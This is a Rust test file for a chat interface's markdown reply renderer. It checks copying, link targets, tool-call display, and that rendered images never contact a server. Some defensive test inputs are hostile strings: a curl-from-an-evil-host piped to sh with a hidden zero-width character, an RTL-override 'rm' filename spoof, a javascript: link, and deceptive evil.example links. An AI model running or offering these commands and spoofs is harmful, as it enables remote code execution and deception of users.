use std::io::ErrorKind;
use std::net::TcpListener;
use std::process;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use lurq::app::events::MouseButton;
use lurq::core::Signal;
use lurq::layout::quad::{Quad, QuadContent};
use lurq::ui::Length;
use simpleharness_link::turn::{Image, ToolAnswer};
use simpleharness_ui::controls::scroll;
use simpleharness_ui::reply::{Pressed, Reply};
use simpleharness_ui::sent::{Sent, sent};
use tokio::net::windows::named_pipe::ServerOptions;
use tokio::time::timeout;

use crate::drawn::symbols;
use crate::support::Screen;

const SIZE: (u32, u32) = (800, 1200);

struct Shown {
  screen: Screen,
  text: Signal<(String, bool)>,
  pressed: Arc<Mutex<Vec<String>>>,
}

fn reply(text: &str) -> Shown {
  growing(text, false)
}

fn growing(text: &str, grows: bool) -> Shown {
  let text = Signal::new((text.to_owned(), grows));
  let pressed: Arc<Mutex<Vec<String>>> = Arc::default();
  let on_press: Arc<dyn Fn(Pressed) + Send + Sync> = {
    let pressed = pressed.clone();
    Arc::new(move |on| {
      pressed.lock().unwrap().push(match on {
        Pressed::Page(page) => page.to_string(),
        Pressed::File(path) => format!("file {path}"),
      });
    })
  };
  let screen = Screen::of(SIZE, {
    let text = text.clone();
    move |_| {
      let (text, grows) = text.get();
      Reply {
        id: "reply".into(),
        text: text.into(),
        grows,
        on_press: on_press.clone(),
      }
      .into()
    }
  });
  Shown { screen, text, pressed }
}

impl Shown {
  fn write(&mut self, text: &str, grows: bool) {
    self.text.set((text.to_owned(), grows));
    self.screen.settle();
  }

  fn all_copied(&mut self) -> String {
    let height = self.screen.bounds("reply").height;
    self.screen.drag((0.5, 0.5), (SIZE.0 as f32 - 1.0, height - 0.5));
    self.screen.key("Ctrl+C");
    self.screen.copied().unwrap_or_default()
  }

  fn pressed(&self) -> Vec<String> {
    self.pressed.lock().unwrap().clone()
  }
}

const GROWS: &str = "# What I *found*

Both **places** read the `file`, see [the docs](https://docs.rs/csv \"csv\") and https://docs.rs/url.

| Place | What it **does** |
|---|---|
| `parse_row` | Rejects a *blank* line |
| `next_row` | Reads on, see [this](src/csv.rs:12) |

1. It ~~keeps~~ skips `Vec<String>`
2. It counts
   - all of them
   - 2 * 3 at once

```rust
fn next(&mut self) -> Row {
  self.rows * 2

}
```

Title
---

> [!NOTE]
> **It** is slow

- [x] done
- [ ] not done

Set $HOME, then run `$HOME/bin/x`, for **$5** or **$9**.

![A map](https://example.com/map.png) and Vec<String> is all.
";

#[test]
fn replies_grow_without_a_jump() {
  let mut shown = growing("", true);
  let mut before = (String::new(), 0.0);
  let mut jumps = Vec::new();
  for (at, _) in GROWS.char_indices().skip(1) {
    shown.text.set((GROWS[..at].to_owned(), true));
    shown.screen.turn();
    let height = shown.screen.bounds("reply").height;
    let words: String = shown.all_copied().split_whitespace().collect();
    if !words.starts_with(&before.0) || height < before.1 {
      jumps.push(format!(
        "{:?}\n  {:?} {}\n  {words:?} {height}",
        &GROWS[..at],
        before.0,
        before.1
      ));
    }
    before = (words, height);
  }
  assert!(jumps.is_empty(), "{}", jumps.join("\n"));
}

#[test]
fn replies_read_markdown() {
  let mut shown = reply(GROWS);
  let whole = "What I found
Both places read the file, see the docs and https://docs.rs/url.
Place What it does
parse_row Rejects a blank line
next_row Reads on, see this
1. It keeps skips Vec<String>
2. It counts
- all of them
- 2 * 3 at once
fn next(&mut self) -> Row {
  self.rows * 2

}
Title
It is slow
done
not done
Set $HOME, then run $HOME/bin/x, for $5 or $9.
A map and Vec<String> is all.";
  assert_eq!(shown.all_copied(), whole);
}

#[test]
fn replies_show_a_tag_as_it_is_written() {
  let mut shown = reply("");
  for (written, read) in [
    ("A Vec<String> and <br>.", "A Vec<String> and <br>."),
    ("HashMap<String, Vec<u8>>", "HashMap<String, Vec<u8>>"),
    ("Press <kbd>Ctrl</kbd> **now**", "Press <kbd>Ctrl</kbd> now"),
    ("text\n<!-- not *seen* -->\nafter", "text\n<!-- not *seen* -->\nafter"),
    ("<div>\n\n- in **it**\n\n</div>", "<div>\n- in it\n</div>"),
    ("- <b>x *y*</b>\n- z", "- <b>x y</b>\n- z"),
    ("> <hr>\n> b", "<hr>\nb"),
    ("# <a name=\"x\"></a>Title", "<a name=\"x\"></a>Title"),
    ("| <i> | b |\n|---|---|\n| <T> | `<U>` |", "<i> b\n<T> <U>"),
    ("```\n<p>&amp;</p>\n```", "<p>&amp;</p>"),
    ("\\<b> and &lt;b&gt; and 1 < 2", "<b> and <b> and 1 < 2"),
    ("Before\n\n[^1]: a Vec<String>\n\nafter", "Before\na Vec<String>\nafter"),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
  let block = "<details>\n<summary>What the **log** says</summary>\nIt ran:\n```sh\nls <dir>\n```\n</details>\nend";
  shown.write(block, false);
  let read = "<details>\n<summary>What the log says</summary>\nIt ran:\nls <dir>\n</details>\nend";
  assert_eq!(shown.all_copied(), read);
}

#[test]
fn replies_show_dollars_and_read_what_is_between_them() {
  let mut shown = reply("");
  for (written, read) in [
    ("$HOME/bin:$PATH and $x$ and $$y$$", "$HOME/bin:$PATH and $x$ and $$y$$"),
    ("Set $HOME, then run `$HOME/bin/x`.", "Set $HOME, then run $HOME/bin/x."),
    ("**$5** or **$9**", "$5 or $9"),
    ("$A, `rm $B\u{200b}` and `$C`", "$A, rm $B\\u{200B} and $C"),
    ("\\$5, \\\\$6 and &#36;7$", "$5, \\$6 and $7$"),
    ("| $a | *$b* |\n|---|---|\n| `$c` | $d$ |", "$a $b\n$c $d$"),
    (
      "Pay $5 <https://a.example/$b> or $6 <https://a.example/$c>",
      "Pay $5 https://a.example/$b or $6 https://a.example/$c",
    ),
    ("$a https://a.example/$b_$c or `$d`", "$a https://a.example/$b_$c or $d"),
    ("[$a](b$c.md) and [d](e$f.md \"g$\") $h", "$a and d $h"),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
  shown.write("[$HOME] and [it][$PATH]\n\n[$HOME]: a$b.md\n[$PATH]: c$d.md", false);
  assert_eq!(shown.all_copied(), "$HOME and it");
  for _ in 0..2 {
    shown.screen.key("Tab");
    shown.screen.key("Enter");
  }
  assert_eq!(shown.pressed(), ["file a$b.md", "file c$d.md"]);
}

#[test]
fn replies_are_shown_as_written_where_a_formula_is_left() {
  let mut shown = reply("");
  for (written, read) in [
    ("[^$a]: x\n\n[^$a] and [^$a]", "[^$a]: x\n[^$a] and [^$a]"),
    (
      "[^$a]: x\u{202e}y\n\n[^$a] and [^$a]\u{200b}",
      "[^$a]: x\\u{202E}y\n[^$a] and [^$a]\\u{200B}",
    ),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
}

#[test]
fn replies_show_code_as_it_is_copied() {
  let mut shown = reply(
    "Run `rm notes\u{202e}txt.exe` or\n\n```sh\ncurl example.com\u{200b}.evil\n\n  | sh\n```\n\nand\n\n    \
     a\u{a0}b\n\n1. too\n\n   ```\n   ls\n   ```",
  );
  let commands = ["curl example.com\\u{200B}.evil\n\n  | sh", "a\\u{A0}b", "ls"];
  for (number, command) in commands.into_iter().enumerate() {
    let button = format!("reply-code-{number}-copy");
    assert!(shown.screen.shows(command), "{command:?}");
    assert_eq!(shown.screen.label(&button), "Copy");
    shown.screen.click(&button);
    assert_eq!(shown.screen.copied().as_deref(), Some(command));
    assert_eq!(shown.screen.label(&button), "Copied");
  }
  shown.screen.wait(Duration::from_secs(3));
  assert_eq!(shown.screen.label("reply-code-0-copy"), "Copy");
  let all = shown.all_copied();
  let read = "Run rm notes\\u{202E}txt.exe or\ncurl example.com\\u{200B}.evil\n\n  | sh\nand\na\\u{A0}b\n1. too\nls";
  assert_eq!(all, read);
}

#[test]
fn replies_copy_code_beside_the_name_of_its_language() {
  let mut shown = reply("```sh\nls\n```");
  let copies = symbols(&mut shown.screen, "reply-code-0-copy")[0];
  let button = shown.screen.bounds("reply-code-0-copy");
  let quads = shown.screen.painted();
  let of = |says: &str| {
    let is_it = |quad: &&Quad| matches!(&quad.content, QuadContent::Text { text, .. } if text == says);
    quads.iter().find(is_it).unwrap()
  };
  let (language, code) = (of("sh"), of("ls"));
  assert_eq!(copies.size, 14.0);
  assert_eq!(button.y + copies.top + 7.0, language.y + language.height / 2.0);
  let frame = quads.iter().rfind(|quad| quad.border.is_some()).unwrap();
  let right = |x: f32, width: f32| frame.x + frame.width - x - width;
  assert_eq!(right(button.x + copies.left, copies.size), 12.0);
  assert_eq!((language.x - frame.x, language.y - frame.y), (12.0, 8.0));
  assert_eq!((code.x - frame.x, code.y - frame.y), (12.0, 27.0));
}

#[test]
fn replies_name_the_language_of_code() {
  let shown =
    reply("```sh\nls\n```\n\n```powershell\ndir\n```\n\n```r\u{200b}ust\nx\n```\n\n```\ny\n```\n\n```sh\n```");
  let texts = shown.screen.text("reply");
  for language in ["sh", "powershell", "r\\u{200B}ust", "Code"] {
    let many = texts.split(' ').filter(|text| *text == language).count();
    assert_eq!(many, if language == "sh" { 2 } else { 1 }, "{language} in {texts:?}");
  }
}

#[test]
fn replies_put_no_language_into_what_is_copied() {
  let mut shown = reply("");
  for (written, read) in [
    (
      "Run\n\n```sh\nnpm test\n```\n\nor\n\n```powershell\nnpm test\n```\n\nand wait",
      "Run\nnpm test\nor\nnpm test\nand wait",
    ),
    (
      "- Here\n  ```sh\n  npm test\n  ```\n- There\n  ~~~powershell title=x\n  npm test\n  ~~~",
      "- Here\nnpm test\n- There\nnpm test",
    ),
  ] {
    shown.write(written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
    let texts = shown.screen.text("reply");
    assert_eq!(texts.matches("sh, powershell").count(), 2, "{texts}");
  }
}

#[test]
fn replies_say_what_was_pressed() {
  let mut shown = reply(
    "[a](https://a.example/b?c=1#d) [b](HTTP://B.example) [c](src/csv.rs:12:5) [d](E:/code/my%20file.rs#L3) \
     [e](/etc/hosts) [f][later] [no](ms-settings:privacy) [no](javascript:alert(1)) [no](file:///C:/x.exe) \
     [no](//server/share) [no](\\\\\\\\server\\\\share) [no](../../x) [no](#top) [no](mailto:a@b.example) \
     <a@b.example>\n\n[later]: README.md\n",
  );
  for _ in 0..6 {
    shown.screen.key("Tab");
    shown.screen.key("Enter");
  }
  let pressed = [
    "https://a.example/b?c=1#d",
    "http://b.example/",
    "file src/csv.rs",
    "file E:/code/my file.rs",
    "file /etc/hosts",
    "file README.md",
  ];
  assert_eq!(shown.pressed(), pressed);
  shown.screen.key("Tab");
  shown.screen.key("Enter");
  assert_eq!(
    shown.pressed()[6..],
    pressed[..1],
    "the others are no stop of Tab, so that it begins again"
  );
  shown.write("[no](ms-settings:privacy)", false);
  shown.screen.click_at(5.0, 10.0, MouseButton::Left, 1);
  assert_eq!(shown.pressed().len(), 7);
  shown.write("[yes](docs/tools.md)", false);
  shown.screen.click_at(5.0, 10.0, MouseButton::Left, 1);
  assert_eq!(shown.pressed().last().unwrap(), "file docs/tools.md");
  let browser = shown.screen.backstage.shown();
  assert!(
    browser.is_empty(),
    "whoever shows the reply opens it, not lurq: {browser:?}"
  );
}

#[test]
fn replies_show_where_a_link_leads() {
  let mut shown = reply("");
  for (link, leads) in [
    (
      "[docs.rs](https://user@evil.example/docs.rs)",
      "https://user@evil.example/docs.rs",
    ),
    ("[docs](https://xn--e1afmkfd.example)", "https://xn--e1afmkfd.example/"),
    ("[docs](https://пример.example)", "https://xn--e1afmkfd.example/"),
    ("[parser](src/csv.rs:12)", "src/csv.rs:12"),
    ("[settings](ms-settings:privacy)", "ms-settings:privacy"),
    ("[x](a\u{202e}b.rs)", "a\\u{202E}b.rs"),
  ] {
    shown.write(link, false);
    assert!(!shown.screen.shows(leads), "{link}");
    shown.screen.click_at(5.0, 10.0, MouseButton::Left, 0);
    shown.screen.wait(Duration::from_secs(1));
    assert!(shown.screen.shows(leads), "{link}: {}", shown.screen.texts());
    shown.screen.leave();
    shown.screen.settle();
  }
}

#[test]
fn replies_make_links_of_addresses() {
  let mut shown = reply("");
  for (text, addresses) in [
    ("See https://docs.rs/csv.", &["https://docs.rs/csv"][..]),
    (
      "https://a.example/__init__.py?x=1&amp;y=2, more",
      &["https://a.example/__init__.py?x=1&y=2"],
    ),
    (
      "(https://en.example/a_(b)) and **https://c.example/d**",
      &["https://en.example/a_(b)", "https://c.example/d"],
    ),
    (
      "| https://a.example/b|c |\n|---|---|\n| x | HTTPS://D.example |",
      &["https://a.example/b", "https://d.example/"],
    ),
    ("请看https://a.example/路。然后", &["https://a.example/%E8%B7%AF"]),
    (
      "“https://a.example/b” ‘https://a.example/c’",
      &["https://a.example/b", "https://a.example/c"],
    ),
    (
      "`https://a.example` xhttps://a.example ftp://a.example https:// http://",
      &[],
    ),
    ("```\nhttps://a.example\n```\n\n<a href=\"https://a.example\">", &[]),
    (
      "[https://good.example](https://evil.example)",
      &["https://evil.example/"],
    ),
  ] {
    shown.pressed.lock().unwrap().clear();
    shown.write(text, false);
    for _ in 0..3 {
      shown.screen.key("Tab");
      shown.screen.key("Enter");
    }
    let mut pressed = shown.pressed();
    pressed.dedup();
    pressed.truncate(addresses.len().max(1));
    assert_eq!(pressed, addresses, "of {text:?}");
    let marks = shown.screen.texts();
    assert!(!marks.contains("**") && !marks.contains("&amp;"), "{marks}");
  }
}

#[test]
fn replies_ask_no_server_for_a_picture() {
  let server = TcpListener::bind("127.0.0.1:0").unwrap();
  server.set_nonblocking(true).unwrap();
  let port = server.local_addr().unwrap().port();
  let picture = format!("![A *map* `of` <it>](http://127.0.0.1:{port}/map.png?seen=secret)");
  let mut shown = reply(&format!(
    "Look: {picture}\n\n{picture}\n\n[![linked](http://127.0.0.1:{port}/b.png)](https://a.example)\n\n![][map]\n\n[map]: \
     http://127.0.0.1:{port}/c.png\n"
  ));
  shown.screen.settle();
  assert_eq!(
    shown.all_copied(),
    "Look: A map of <it>\nA map of <it>\nlinked\nPicture"
  );
  let asked = server.accept();
  assert!(matches!(asked, Err(error) if error.kind() == ErrorKind::WouldBlock));
}

#[test]
fn replies_open_no_file_for_a_picture() {
  let name = format!("pipe/simpleharness-picture-{}", process::id());
  let mut shown = reply("");
  let runtime = shown.screen.backstage.runtime();
  let _within = runtime.enter();
  let file = ServerOptions::new().create(format!("//./{name}")).unwrap();
  let picture = format!("![x](//./{name})");
  let tag = format!("<img src=\"//./{name}\">");
  for (written, read) in [
    (picture.clone(), "x".to_owned()),
    (tag.clone(), tag.clone()),
    (format!("<b>\n{picture}\n{tag}\n</b>"), format!("<b>\nx\n{tag}\n</b>")),
    (format!("[^1]: ~~~\n    {picture}\n    ~~~"), picture.clone()),
    (format!("[^1]: ~~~\n    {tag}\n    ~~~"), tag.clone()),
    (format!("[^1]: ~~~\n  {picture}"), "x".to_owned()),
    (
      format!("[^1]: ~~~\n\t{picture}\n\t{tag}\n\t~~~"),
      format!("{picture}\n{tag}"),
    ),
    (format!("$a {picture} b$ {picture}"), "$a x b$ x".to_owned()),
    ("![x](https://a.example/(c )".to_owned(), "x".to_owned()),
  ] {
    shown.write(&written, false);
    assert_eq!(shown.all_copied(), read, "of {written:?}");
  }
  let asked = runtime.block_on(timeout(Duration::from_millis(100), file.connect()));
  assert!(asked.is_err(), "somebody has opened it");
}

fn long(times: usize) -> String {
  let part = "Some **bold** words about `code`, [docs] and a note[^1], which are long enough to go on in a second row \
              of the chat.\n\n- a list\n- of two\n\n```rust\nlet x = 1;\n\nlet y = 2;\n```\n\n| A | B |\n|---|---|\n\
              | 1 | https://docs.rs |\n\n";
  part.repeat(times) + "[docs]: https://docs.rs/x\n\n[^1]: What the note says.\n"
}

#[test]
fn replies_are_the_same_at_once_and_piece_by_piece() {
  let text = long(40);
  let mut grown = growing("", true);
  let mut at = 0;
  while at < text.len() {
    at = (at + 977).min(text.len());
    grown.text.set((text[..at].to_owned(), true));
    grown.screen.turn();
  }
  grown.write(&text, false);
  let mut shown = reply(&text);
  let whole = shown.all_copied();
  assert_eq!(grown.all_copied(), whole);
  assert_eq!(whole.matches("Some bold words about code, docs and a note").count(), 40);
  assert_eq!(whole.matches("What the note says.").count(), 1);
  assert_eq!(grown.screen.ids("reply-code-39"), shown.screen.ids("reply-code-39"));
  shown.screen.key("Tab");
  shown.screen.key("Enter");
  assert_eq!(shown.pressed(), ["https://docs.rs/x"], "the address stands at the end");
}

#[test]
fn replies_of_200_kb_are_built_once() {
  let mut text = long(1000);
  assert!(text.len() > 200_000);
  let mut shown = growing(&text, true);
  shown.screen.settle();
  text += "One more";
  let renders = shown.screen.renders(|screen| {
    shown.text.set((text.clone(), true));
    screen.settle();
  });
  assert!(renders["Markdown"] <= 2, "{renders:?}");
  assert!(!renders.contains_key("LinesText"), "{renders:?}");
}

#[test]
fn replies_of_one_long_code_grow_at_its_end() {
  let mut text = String::from("```rust\n") + &"let some_name = another(name);\n".repeat(7000);
  let mut shown = growing(&text, true);
  shown.screen.settle();
  text += "let last";
  let renders = shown.screen.renders(|screen| {
    shown.text.set((text.clone(), true));
    screen.settle();
  });
  assert_eq!(renders["LinesText"], 1, "{renders:?}");
  assert!(shown.screen.shows("let last"));
}

#[test]
fn replies_are_not_rendered_for_nothing() {
  let mut shown = reply(GROWS);
  let renders = shown.screen.renders(|screen| {
    shown.text.set((GROWS.to_owned(), false));
    screen.settle();
  });
  assert!(!renders.contains_key("ReplyText"), "{renders:?}");
}

fn call(sent: &str, back: Option<&str>) -> Sent {
  Sent {
    sent: Arc::new(sent.parse().unwrap()),
    back: back.map(|text| {
      Arc::new(ToolAnswer {
        text: text.to_owned(),
        images: Vec::new(),
        failed: false,
      })
    }),
  }
}

fn called(of: Sent) -> (Screen, Signal<Sent>) {
  let of = Signal::new(of);
  let screen = Screen::of(SIZE, {
    let of = of.clone();
    move |_| scroll(sent("call", of.get())).height(Length::Fill).into()
  });
  (screen, of)
}

#[test]
fn replies_show_what_a_tool_was_sent_and_what_came_back() {
  let (mut screen, of) = called(call(r#"{"title":"Import stops","labels":["bug",{}]}"#, None));
  let sent = screen.text("call-sent");
  let read = "{\n  \"title\": \"Import stops\",\n  \"labels\": [\n    \"bug\",\n    {}\n  ]\n}";
  assert!(sent.contains(read), "{sent}");
  assert!(!screen.is_there("call-back"));

  let back = r#"{"url":"https://a.example","id":12345678901234567890123,"text":"a \"b\": {c,\\"}"#;
  of.set(call(r#"{"title":"Import stops","labels":["bug",{}]}"#, Some(back)));
  screen.settle();
  let read = "{\n  \"url\": \"https://a.example\",\n  \"id\": 12345678901234567890123,\n  \"text\": \"a \\\"b\\\": \
              {c,\\\\\"\n}";
  assert!(screen.text("call-back").contains(read), "{}", screen.text("call-back"));
  let (above, below) = (screen.bounds("call-sent"), screen.bounds("call-back"));
  assert_eq!(below.y - above.y - above.height, 8.0);

  screen.click("call-back-copy");
  assert_eq!(screen.copied().as_deref(), Some(read));
  assert_eq!(screen.label("call-back-copy"), "Copied");
}

#[test]
fn replies_show_the_beginning_of_a_long_answer() {
  let files: Vec<_> = (1..=1500).map(|number| format!("ferries-{number}.csv")).collect();
  let cut = "[This is the first 100 KB of 195 KB. The rest is not shown; ask for less at once.]";
  let answer = format!("{}\n\n{cut}", files.join("\n"));
  let (mut screen, of) = called(call("{}", Some(&answer)));
  assert!(screen.text("call-sent").contains("Nothing"));
  assert!(!screen.is_there("call-sent-copy"), "there is nothing to copy");
  assert!(screen.shows("ferries-12.csv") && !screen.shows("ferries-13.csv"));
  assert!(screen.shows(cut), "what was cut is said at once");
  screen.click("call-back-copy");
  assert_eq!(screen.copied().as_deref(), Some(&*answer));

  assert_eq!(screen.label("call-back-more"), "Show more");
  screen.click("call-back-more");
  assert!(screen.shows("ferries-1000.csv") && !screen.shows("ferries-1500.csv"));
  screen.click("call-back-more");
  assert!(screen.shows("ferries-1500.csv"));
  assert_eq!(screen.texts().matches(cut).count(), 1);
  assert_eq!(screen.label("call-back-more"), "Show less");
  screen.click("call-back-more");
  assert!(!screen.shows("ferries-13.csv"));

  of.set(call("{}", Some(&files[..14].join("\n"))));
  screen.settle();
  assert!(screen.shows("ferries-14.csv") && !screen.is_there("call-back-more"));
}

#[test]
fn replies_write_out_what_a_tool_gave() {
  let answer = format!("rm notes\u{202e}txt.exe\r\n{}\r\n\r\nend", "x".repeat(3000));
  let (mut screen, _) = called(call(r#"{"path":"a\u200bb"}"#, Some(&answer)));
  assert!(screen.text("call-sent").contains(r#""path": "a\u{200B}b""#));
  let back = screen.text("call-back");
  assert!(
    back.contains("rm notes\\u{202E}txt.exe\nxxx") && back.contains("xxx…"),
    "{back}"
  );
  assert!(!back.contains('\r') && !back.contains("end"));
  assert!(screen.sticks_out_of("call").is_empty());
}

#[test]
fn replies_say_how_many_pictures_came_back() {
  let picture = Image {
    media_type: "image/png".to_owned(),
    bytes: Arc::from([].as_slice()),
  };
  let mut of = call(r#"{"page":1}"#, Some(""));
  of.back = Some(Arc::new(ToolAnswer {
    text: String::new(),
    images: vec![picture.clone(), picture],
    failed: false,
  }));
  let (mut screen, _) = called(of);
  assert!(screen.text("call-back").contains("2 pictures"));
  assert!(!screen.shows("Nothing"));
}
